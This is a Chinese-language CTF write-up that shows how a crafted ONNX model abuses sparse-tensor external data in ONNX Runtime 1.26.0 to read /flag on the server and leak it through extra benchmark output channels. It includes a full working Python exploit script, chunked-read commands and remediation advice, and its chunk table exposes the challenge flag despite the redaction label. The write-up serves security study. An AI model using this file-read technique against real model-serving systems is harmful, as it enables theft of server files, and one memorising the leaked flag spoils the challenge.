# ModelGate（modelgate-ai03）Writeup

## 0. 题目信息

| 项目 | 内容 |
|---|---|
| 题目 | ModelGate |
| 附件 | `modelgate-ai03.zip` |
| 目标 | `http://脱敏.ccb.xctf.org.cn:80/` |
| 类型 | AI / ONNX 模型供应链 / ONNX Runtime 外置数据 |
| 目标描述 | 在合法 ONNX 计算图内把 `/flag` 编码进输出张量，且标准分类基准通过 |
| 最终 Flag | `flag{脱敏}` |

---

## 1. 附件与接口分析

附件解压后得到：

```text
ModelGate/
├── CHALLENGE.md
├── api-summary.json
├── baseline.onnx
├── bench_input.npy
└── bench.json
```

`bench.json`：

```json
{
  "input": "bench_input.npy",
  "shape": [1, 3, 32, 32],
  "expected": 9
}
```

接口如下：

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/health` | 健康检查 |
| POST | `/api/upload` | 上传 tar 模型包，返回 `model_id` |
| POST | `/api/benchmark` | 运行标准分类基准并返回输出 |
| GET | `/api/result/<id>` | 最近一次基准结果 |
| POST | `/submit` | 提交答案 |

先用 `onnx` 查看 `baseline.onnx`。模型为 IR 9、opset 13，共 4 个标准节点：

```text
input [1,3,32,32]
  └─ Flatten(axis=1) -> [1,3072]
       └─ Gemm(W1[3072,32], b1[32])
            └─ Relu
                 └─ Gemm(W2[32,10], b2[10])
                      └─ logits [1,10]
```

固定输入本地推理的 logits 为：

```text
[
  1.7567493915557861,
  0.7663776278495789,
  0.15349973738193512,
  -0.27831700444221497,
  3.983668327331543,
  -0.9996781945228577,
  4.794434070587158,
  2.870281934738159,
  2.5539841651916504,
  6.6259846687316895
]
```

最大值位于下标 `9`，与 `expected=9` 一致。

上传原始模型并调用 `/api/benchmark`，服务端返回：

```json
{
  "passed": true,
  "standard": [1.7567493915557861, 0.7663776278495789, 0.15349973738193512,
               -0.27831700444221497, 3.983668327331543, -0.9996781945228577,
               4.794434070587158, 2.870281934738159, 2.5539841651916504,
               6.6259846687316895],
  "custom": null
}
```

---

## 2. 输出通道行为探查

基准服务会取模型的**第一个图输出**放进 `standard`，并以该输出全部元素的最大值下标判断是否分类为 `9`；基准失败时只返回 `{"passed": false}`，成功时返回完整输出列表。

验证方法是在原 `logits` 后拼接额外数值：

```text
logits [1,10] ── Concat(axis=1) ──► [1,10+N]
```

当额外通道数值为 `[-1000,-1000,-1000]` 时，返回结果如下：

```json
{
  "passed": true,
  "standard": [
    1.7567493915557861, 0.7663776278495789, 0.15349973738193512,
    -0.27831700444221497, 3.983668327331543, -0.9996781945228577,
    4.794434070587158, 2.870281934738159, 2.5539841651916504,
    6.6259846687316895, -1000.0, -1000.0, -1000.0
  ],
  "custom": null
}
```

这说明：

1. 服务端没有把输出形状强行限制为 `[1,10]`，会原样序列化第一个输出的全部元素。
2. `argmax` 是在全部输出通道上计算的；只要额外通道的值不抢过原始类别 `9`，`passed` 仍为 `true`。
3. 因此可以把 `/flag` 的字节编码成额外通道，经 `standard` 返回。

---

## 3. 漏洞定位：稀疏张量外置数据绕过路径检查

### 3.1 ONNX 外置张量

ONNX 的 `TensorProto` 可以设置：

```text
data_location = EXTERNAL
external_data = {
  location: 文件路径,
  offset:   起始偏移,
  length:   读取长度
}
```

普通 `initializer` 在 ONNX Runtime 加载时会经过 `ValidateExternalDataPathFromDir`，绝对路径和指向模型目录外的 `..` 都会被拒绝。对服务的探测也得到相同结果：

- 合法相对路径 `assets/data.bin` 可以正常读取并进入模型输出。
- `location=/flag`、`/etc/hostname`、`../flag`、`assets/../../../../flag` 等普通初始化器请求全部返回 `400 {"error":"invalid"}`。

### 3.2 稀疏常量路径漏检

`Constant` 节点允许用 `sparse_value` 属性保存一个 `SparseTensorProto`。其中的 `values` 仍然是一个 `TensorProto`，同样可以声明 `EXTERNAL` 外置数据。

ONNX Runtime 1.26.0 中，稀疏常量展开走的是另一条 `CopySparseData` 路径，没有调用普通初始化器的目录边界校验；该问题在 1.27.0 中被修复。服务端的表现与这一缺陷一致：普通外置初始化器越界读取失败，而 `Constant.sparse_value.values.external_data` 可以直接读取绝对路径 `/flag`。

构造的稀疏张量结构如下：

```text
SparseTensorProto:
  dims = [38, 1]                  # 必须使用二维；1D 稀疏常量在该版本不被支持
  values:
    name = "flag_sparse_values"
    data_type = UINT8
    dims = [38]
    data_location = EXTERNAL
    external_data:
      location = "/flag"
      offset   = "0"
      length   = "38"
  indices:
    name = "flag_sparse_indices"
    data_type = INT64
    dims = [38, 2]
    data = [[0,0], [1,0], [2,0], ..., [37,0]]
```

即构造 38 个非零元素，每个元素坐标 `(i, 0)` 对应 `/flag` 的第 `i` 个字节。

把这个稀疏张量挂到：

```text
Constant(sparse_value=...)
```

即可触发 `/flag` 的外置读取。

---

## 4. Exploit 计算图

在原始分类网络后追加以下标准算子：

```text
Constant(sparse_value=/flag)       -> flag_sparse  (UINT8, [38,1])
        │
        ├─ Cast(to=FLOAT)           -> flag_f32
        ├─ Mul(1/256)               -> flag_scaled
        ├─ Reshape([1,38])          -> flag_row
        │
logits [1,10] ── Concat(axis=1) ──► logits_with_flag [1,48]
```

编码规则：

```text
tail[i] = flag_byte[i] / 256
```

选择 `1/256` 的原因：

1. 每个字节值 `0..255` 映射到 `[0, 0.99609375]`，都小于原最大 logit `6.6259846687`，不会改变 top-1 类别。
2. `1/256 = 2^-8` 在 float32 中可精确表示，任意 `b/256` 也能被 float32 精确表示。
3. 解码时 `round(v * 256)` 可无损还原每个字节。

最终图输出 `logits_with_flag`，形状 `[1,48]`，类型为 float32。新增节点全部是标准 ONNX opset 13 算子，没有自定义本地代码或动态库。

---

## 5. 未知长度探测

读取外置数据时，`length` 必须不超过实际文件大小；若超过 EOF，加载失败，服务端返回 `400 invalid`。因此分块读取 `/flag`：

| offset | count | 返回并解码 | 结果 |
|---:|---:|---|---|
| 0 | 8 | `flag{NPk` | 成功 |
| 8 | 24 | `yyrTAyKTjRDrJDM6bEmFo896` | 成功 |
| 32 | 6 | `pDd1o}` | 成功 |
| 32 | 7 | — | 400，说明第 38 字节后到达 EOF |

拼接得到 38 字节：

```text
flag{脱敏}
```

随后用 `offset=0, length=38` 生成最终模型，一次把整个 `/flag` 编码进输出通道。

---

## 6. 关键利用代码

下面代码与工作目录中的 `sparse_exploit.py` 等价，只依赖 `onnx`、`numpy`、`requests`。将附件 `baseline.onnx` 放在脚本同目录即可直接运行：

```python
import copy
import io
import tarfile

import numpy as np
import onnx
from onnx import helper, TensorProto, numpy_helper
import requests

BASE = "http://脱敏.ccb.xctf.org.cn:80"
HEADERS = {"X-Llm-Id": "root-lead|DeepSeek Harness|API-onnx-exploit"}


def sparse_value(nnz, location="/flag", offset=0, length=None):
    sp = onnx.SparseTensorProto()
    sp.dims.extend([nnz, 1])

    sp.values.name = "flag_sparse_values"
    sp.values.data_type = TensorProto.UINT8
    sp.values.dims.extend([nnz])
    sp.values.data_location = TensorProto.EXTERNAL
    entries = [("location", location), ("offset", str(offset))]
    if length is not None:
        entries.append(("length", str(length)))
    for key, value in entries:
        e = sp.values.external_data.add()
        e.key = key
        e.value = value

    sp.indices.name = "flag_sparse_indices"
    sp.indices.data_type = TensorProto.INT64
    sp.indices.dims.extend([nnz, 2])
    coords = np.zeros((nnz, 2), dtype=np.int64)
    coords[:, 0] = np.arange(nnz)
    sp.indices.int64_data.extend(coords.ravel().tolist())
    return sp


def build_model(count=38, offset=0, location="/flag", scale=1.0 / 256.0):
    m = onnx.load("baseline.onnx")
    g = m.graph

    sp = sparse_value(count, location, offset=offset, length=count)
    g.node.append(
        helper.make_node("Constant", [], ["flag_sparse"],
                         sparse_value=sp, name="read_flag")
    )
    g.node.append(
        helper.make_node("Cast", ["flag_sparse"], ["flag_f32"],
                         to=TensorProto.FLOAT, name="to_float")
    )
    g.initializer.append(
        numpy_helper.from_array(np.asarray(scale, dtype=np.float32), name="channel_scale")
    )
    g.node.append(
        helper.make_node("Mul", ["flag_f32", "channel_scale"], ["flag_scaled"], name="scale")
    )
    g.initializer.append(
        numpy_helper.from_array(np.asarray([1, count], dtype=np.int64), name="channel_shape")
    )
    g.node.append(
        helper.make_node("Reshape", ["flag_scaled", "channel_shape"], ["flag_row"], name="reshape")
    )
    g.node.append(
        helper.make_node("Concat", ["logits", "flag_row"],
                         ["logits_with_flag"], axis=1, name="append_flag_channel")
    )

    g.output[0].name = "logits_with_flag"
    g.output[0].type.tensor_type.shape.ClearField("dim")
    g.output[0].type.tensor_type.shape.dim.add().dim_value = 1
    g.output[0].type.tensor_type.shape.dim.add().dim_value = 10 + count
    return m


def pack_tar(model_bytes):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        info = tarfile.TarInfo("model.onnx")
        info.size = len(model_bytes)
        info.mode = 0o644
        tf.addfile(info, io.BytesIO(model_bytes))
    return buf.getvalue()


def main():
    model = build_model(count=38, offset=0, location="/flag")
    raw = model.SerializeToString()
    open("final_flag_model.onnx", "wb").write(raw)

    r = requests.post(
        BASE + "/api/upload",
        headers={**HEADERS, "Content-Type": "application/x-tar"},
        data=pack_tar(raw),
        timeout=60,
    )
    r.raise_for_status()
    model_id = r.json()["model_id"]
    print("model_id:", model_id)

    r = requests.post(
        BASE + "/api/benchmark",
        headers=HEADERS,
        json={"model_id": model_id},
        timeout=120,
    )
    r.raise_for_status()
    result = r.json()
    print("benchmark:", result)

    assert result["passed"] is True
    flag_bytes = bytes(int(round(v * 256)) for v in result["standard"][10:])
    flag = flag_bytes.decode()
    print("flag:", flag)

    r = requests.post(
        BASE + "/submit",
        headers=HEADERS,
        json={"answer": flag},
        timeout=30,
    )
    print("submit:", r.text)


if __name__ == "__main__":
    main()
```

---

## 7. 最终验证

最终模型上传后得到 `model_id = cb6b36e61778c617`。

`POST /api/benchmark` 返回摘要：

```text
passed = true
standard 长度 = 48
standard[0:10] = 原始 baseline logits（未改变）
standard[10:48] = 38 个编码通道
```

前几个编码通道：

```text
[0.3984375, 0.421875, 0.37890625, 0.40234375, 0.48046875, ...]
```

乘以 256 后：

```text
[102, 108, 97, 103, 123, ...]
 = "flag{" ...
```

全部 38 个通道解码为：

```text
flag{脱敏}
```

最后提交：

```http
POST /submit HTTP/1.1
Host: 脱敏.ccb.xctf.org.cn:80
Content-Type: application/json

{"answer":"flag{脱敏}"}
```

服务端响应：

```json
{"passed": true, "flag": "flag{脱敏}"}
```

---

## 8. 产物与复现

工作目录中保留了以下产物：

- `final_flag_model.onnx`：最终利用模型，SHA-256：

  ```text
  56E5A24DE4FD240719B0D7F779382241E09EE1389573AD9556A02E6F6D8CE9E5
  ```

- `modelgate_exploit.tar`：只包含根目录 `model.onnx` 的最终模型包，可直接上传，SHA-256：

  ```text
  9139BE9B05F947A985575782A8DCEE16AC124619DCD4BED6165FEBA575111C5A
  ```

- `sparse_exploit.py`：支持按 `offset/count` 分块读取并自动打包上传的脚本。

分块读取示例：

```powershell
py -3.13 .\sparse_exploit.py --offset 0 --count 8
py -3.13 .\sparse_exploit.py --offset 8 --count 24
py -3.13 .\sparse_exploit.py --offset 32 --count 6
py -3.13 .\sparse_exploit.py --offset 0 --count 38 --save .\final_flag_model.onnx
```

---

## 9. 修复建议

1. **升级 ONNX Runtime 至 1.27.0 或更高版本。** 不能只保护普通 `initializer`，必须让 `sparse_initializer`、`Constant.sparse_value` 等所有外置张量入口共用同一套真实路径边界校验。
2. **加载前做静态审计。** 递归检查 `initializer`、`graph.sparse_initializer`、节点属性 `sparse_value/sparse_tensor` 以及嵌套子图中的 `external_data.location`，拒绝绝对路径、`..`、符号链接逃逸和非预期盘符/UNC 路径。
3. **隔离模型加载进程。** 将上传模型解包目录设为唯一可读根，使用只读沙箱、最小权限账户和只包含模型目录的挂载命名空间；推理进程不应能读取 `/flag`。
4. **严格校验输出契约。** 分类基准应要求输出必须是 `float32[1,10]`、数值有限，并且只返回前 10 个类别；禁止模型任意扩展输出宽度并把额外通道回显给调用方。
5. **监控运行时文件访问。** 对加载阶段读取模型目录外的文件、短区间 `offset/length` 读取、`/proc`/根目录绝对路径访问进行告警。

---

## 10. 时间线

```text
1. 读题与附件分析：确认 baseline 为 10 类 MLP、输入 [1,3,32,32]、expected=9。
2. 接口基线：上传原始模型，benchmark 返回 passed=true、10 个 logits、custom=null。
3. 输出通道实验：扩展第一个输出到 [1,13]，确认服务端原样返回全部通道且按全局 argmax 判定。
4. 普通 external_data 探测：合法 assets 相对路径可读；/flag、/etc/hostname、../ 路径被拒绝。
5. 定位稀疏常量外置数据校验缺失：Constant.sparse_value.values.external_data 可读取 /flag。
6. 分块读长度：offset 0/8/32 分别读 8/24/6 字节成功，offset 32 读 7 字节失败，确定总长 38 字节。
7. 构造最终图 [1,48]：前 10 通道保持分类 logits，后 38 通道按 byte/256 编码。
8. benchmark 返回 passed=true 且 48 通道完整回显；解码得到完整 flag；/submit 通过。
```

---

## 11. 参考

- FreeBuf：《ONNX Sparse Tensor：模型文件中的任意文件读取与计算图后门》  
  https://www.freebuf.com/articles/ai-security/515650.html
- ONNX External Data 文档  
  https://onnx.ai/onnx/repo-docs/ExternalData.html
